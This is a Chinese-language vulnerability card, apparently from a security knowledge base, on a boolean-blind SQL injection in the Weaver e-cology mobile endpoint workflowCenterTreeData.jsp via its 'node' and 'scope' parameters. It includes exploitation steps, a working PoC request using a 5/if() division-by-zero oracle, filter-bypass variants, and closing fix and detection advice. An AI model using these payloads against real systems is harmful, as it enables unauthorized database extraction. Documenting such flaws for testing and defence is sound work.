---
id: web-generic-sqli-weaver-mobile-workflowcentertree-node
title: 泛微移动端 workflowCenterTreeData.jsp 的 node 参数 SQL 注入：type_value 按下划线拆分后 value 直拼 workflowtype，用 5/if() 布尔差分盲注
type: scenario
domain: web
path: web/generic/sqli
technique: weaver-mobile-workflowcentertree-node-sqli
tags:
- java
- sqli
- weaver
- ecology
- mobile
- boolean-blind
- division-oracle
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V975
  verified_at: '2026-11-20T21:03:59+08:00'
  notes: 已对照原文及5张图核对：源码拆分/拼接点、scope 拼接、5/if 除零差分与真假响应（真返回工作流树、假返回[]）均一致；未在实机复现，原文未给固定版本号（称最新版已修复）故未设 affected_versions
url: /docs/web/generic/sqli/web-generic-sqli-weaver-mobile-workflowcentertree-node/
draft: false
kb_aliases:
- workflowCenterTreeData.jsp 注入
- 泛微 node 参数注入
- wftype_ 注入
- mobileconfig scope 注入
- 5/if() 布尔盲注
- 泛微移动端 SQL 注入
---

## 一句话结论

泛微 e-cology 移动端 `/mobile/workflowCenterTreeData.jsp` 把 `node` 按 `_` 拆成 `type_value`，`type` 为 `wftype` 时把 `value` 直接拼进 `select ... from workflow_base where ... and workflowtype=<value>`；`scope` 也被直接拼进 `mobileconfig` 查询。传 `node=wftype_5/if(ascii(substr(user(),1,1))=114,1,0)` 时，条件真则 `5/1` 返回正常树数据、条件假则 `5/0` 触发除零错误返回空数组，形成稳定的布尔盲注。

## 原理

- **入口与拆分**：JSP 取 `node=Util.null2String(request.getParameter("node"))`，再 `Util.TokenizerString2(node,"_")` 以 `_` 分割，`arrNode[0]` 为 `type`、`arrNode[1]` 为 `value`。当 `type` 等于 `wftype` 时进入工作流类型分支。
- **拼接点**：`rs.executeSql("select id,workflowname from workflow_base where isvalid='1' and workflowtype="+value)`，`value` 未加引号、未参数化，直接成为 SQL 表达式的一部分；同文件中 `mc_scope="+scope+"` 的三条 `mobileconfig` 查询也存在同类拼接。
- **为什么用 `5/if(...)`**：注入点在数值上下文（`workflowtype=` 后无引号），不需要闭合引号；用 `5/if(条件,1,0)` 让条件真时表达式为 `5/1=5`（返回对应工作流类型下的数据），条件假时为 `5/0`，数据库抛除零错误，脚本捕获后返回空 JSON 数组——真/假两种响应差异明显，适合布尔盲注。
- **数据流**：`if` 内可用 `ascii(substr(user(),1,1))` 等函数逐字符推断数据库用户、库名、表数据；响应是 JSON 数组，正常时有 `id`/`text`/`leaf` 等字段，假分支为 `[]`。
- **触发前提**：该 JSP 通过移动端访问（案例请求带 `ecology_JSessionid` 等 Cookie，但注入点在参数解析之后，是否需要会话取决于部署的鉴权配置；原文未说明必须登录，测试时先确认未授权可达性）。

## 触发条件

- 目标为未修复该漏洞的泛微 e-cology 版本，`/mobile/workflowCenterTreeData.jsp` 可访问。
- `node` 参数可控且 `type` 能进入 `wftype` 分支（`node=wftype_<payload>`）。
- 数据库错误不会导致整页 500 而是返回空结果/可区分响应（案例为 Resin + JSON 接口）。
- 测试需授权；布尔盲注请求量较大，注意频率与业务影响。

## 利用步骤

1. 访问 `/mobile/workflowCenterTreeData.jsp?scope=1&node=wftype_1`，确认返回工作流树 JSON（正常基线）。
2. 构造 `node=wftype_5/if(ascii(substr(user(),1,1))=114,1,0)`，观察响应：真值返回树数据，假值返回 `[]`。
3. 改变 `if` 条件逐字符提取数据（user()、database()、表名等）；也可用 `case when`、`and` 等表达式替代 `if`。
4. 关注 `scope` 参数：同类拼接点可尝试 `scope=1 and 1=1` / `1 and 1=2` 等差分。
5. 控制请求间隔，保存请求与响应作为证据；避免使用会锁表/高耗时的函数。

## PoC

```http
GET /mobile/workflowCenterTreeData.jsp?scope=1&node=wftype_5/if(ascii(substr(user(),1,1))=114,1,0) HTTP/1.1
Host: target
Cookie: ecology_JSessionid=<会话>
X-Requested-With: XMLHttpRequest
```

```text
# 条件真（user() 首字符 ascii=114，即 r）：workflowtype=5/1，返回树数据
[{"draggable":false,"checked":false,"id":"wf_10","text":"出库申请","leaf":true}, ...]

# 条件假：workflowtype=5/0 除零错误，接口返回空数组
[]
```

## 变体与关联

- **scope 注入**：`mc_scope="+scope+"` 出现在三条 `mobileconfig` 查询中，可单独测试布尔/报错差异。
- **其它拆分参数**：同类 `type_value` 模式下，`value` 进入 `workflowtype=`、`workflow_base` 等数值/字符串上下文时按上下文选择闭合方式。
- **泛微其它 SQLi**：e-cology/e-office 各入口的注入卡见 [[web-generic-sqli-weaver-e9-browser-jsp-double-slash-sqli]]、[[web-generic-sqli-weaver-e9-doc-out-more-list-boolean-blind]]、[[web-generic-sqli-weaver-eoffice10-im-socketio-loginuserid-union]]、[[web-generic-sqli-weaver-mobilemode-runsql-datasource-bypass]]。
- **盲注替代**：若 `if` 被过滤，可用 `case when`、`and`、`or`、`between` 等构造布尔；若除零报错被统一处理，改用内容/长度差异或时间函数。
- **边界**：方法改为预编译、`value` 做 `intval`/白名单、或接口统一鉴权时，本链不成立。

## 检测与防御

- **修复**：`node`/`scope` 等参数走预编译或严格类型校验（`value` 只允许数字、`scope` 白名单）；修复版本升级。
- **加固**：移动端接口统一鉴权；对 `node` 中含 `/`、`if(`、`case`、`substr`、`ascii` 等关键字做检测；数据库错误不返回差异化结果。
- **检测**：`node` 参数出现 `_` 后跟表达式、响应在树数据与空数组之间反复切换、同一会话高频访问 `workflowCenterTreeData.jsp`；数据库除零错误日志激增。
